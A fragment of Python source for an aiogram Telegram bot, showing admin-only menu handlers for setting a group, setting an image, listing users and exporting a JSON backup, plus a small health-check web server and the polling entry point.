@router.callback_query(F.data == "admin_setgc")
async def cb_admin_setgc(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Send <code>/laudapromax -100xxxxxxxxxx</code>")
    await c.answer()

@router.callback_query(F.data == "admin_setimage")
async def cb_admin_setimage(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    await c.message.answer("Reply to photo with <code>/setimage</code>")
    await c.answer()

@router.callback_query(F.data == "admin_users")
async def cb_admin_users(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    users = STATE.get("users", {})
    if not users: await c.answer("No users."); return
    lines = [f"<code>{uid}</code> — {'✅' if info.get('access') else '❌'}"
             for uid, info in list(users.items())[:50]]
    await c.message.answer("Users\n" + "\n".join(lines))
    await c.answer()

@router.callback_query(F.data == "admin_backup")
async def cb_admin_backup(c: CallbackQuery):
    if not is_admin(c.from_user.id): return await c.answer()
    payload = build_backup_payload()
    blob = json.dumps(payload, indent=2).encode("utf-8")
    stamp = datetime.utcnow().strftime("%Y%m%d_%H%M%S")
    filename = f"funbot_backup_{stamp}.json"
    await c.message.answer_document(
        document=BufferedInputFile(blob, filename=filename),
        caption="Backup — reply with /restore to restore.",
        parse_mode=ParseMode.HTML,
    )
    await c.answer()

# ═══════════════════════════════════════════════════════════════
# HEALTH & MAIN
# ═══════════════════════════════════════════════════════════════
async def health(request):
    return web.json_response({"status": "ok", "uptime": int(time.time())})

async def start_health_server():
    app = web.Application()
    app.router.add_get("/", health)
    app.router.add_get("/health", health)
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT)
    await site.start()
    log.info(f"Health server on :{PORT}")

async def main():
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN env required")
    await start_health_server()
    log.info(f"Starting bot polling... conc={CONCURRENCY} retry_conc={RETRY_CONCURRENCY} "
             f"max_attempts={MAX_ATTEMPTS} api_timeout={API_TIMEOUT}s "
             f"socks={SOCKS_AVAILABLE}")
    await dp.start_polling(bot, allowed_updates=dp.resolve_used_update_types())

if __name__ == "__main__":
    asyncio.run(main())
